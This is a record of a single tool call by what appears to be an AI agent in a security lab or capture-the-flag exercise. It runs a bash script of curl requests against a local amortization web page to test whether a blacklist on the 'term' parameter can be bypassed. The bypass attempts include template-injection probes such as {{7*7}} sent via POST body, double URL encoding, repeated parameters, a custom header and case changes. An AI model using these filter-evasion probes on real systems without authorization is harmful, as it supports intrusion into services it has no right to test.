# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 term 经 POST 体、双编码、重复参数、Header 传入时黑名单是否被绕过","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"set -u\nU=http://127.0.0.1:33074/amortization\nprobe() { code=$(curl -s -o /tmp/b.out -w '%{http_code}' \"$@\"); rows=$(grep -c '\u003ctr\u003e' /tmp/b.out || true); printf 'status=%s tr_rows=%s size=%s body=%s\\n' \"$code\" \"$rows\" \"$(wc -c \u003c /tmp/b.out)\" \"$(head -c 70 /tmp/b.out | tr '\\n' ' ')\"; }\necho '1) POST body term={{7*7}} with query term=60'\nprobe -G --data-urlencode 'term=60' \"$U\" -X POST -d 'term={{7*7}}'\necho '2) POST body only term={{7*7}}'\nprobe \"$U\" -X POST -d 'term={{7*7}}'\necho '3) double-encoded {{7*7}}'\nprobe \"$U?term=%257B%257B7%252A7%257D%257D\"\necho '4) repeated param term=60\u0026term=7*7'\nprobe \"$U?term=60\u0026term=7*7\"\necho '5) repeated param term=7*7\u0026term=60'\nprobe \"$U?term=7*7\u0026term=60\"\necho '6) header X-Term={{7*7}} with term=60'\nprobe -H 'X-Term: {{7*7}}' \"$U?term=60\"\necho '7) query param case TERM=7*7'\nprobe \"$U?TERM=7*7\"","timeout":60},"identifier":"filter_bypass_surface"}
```

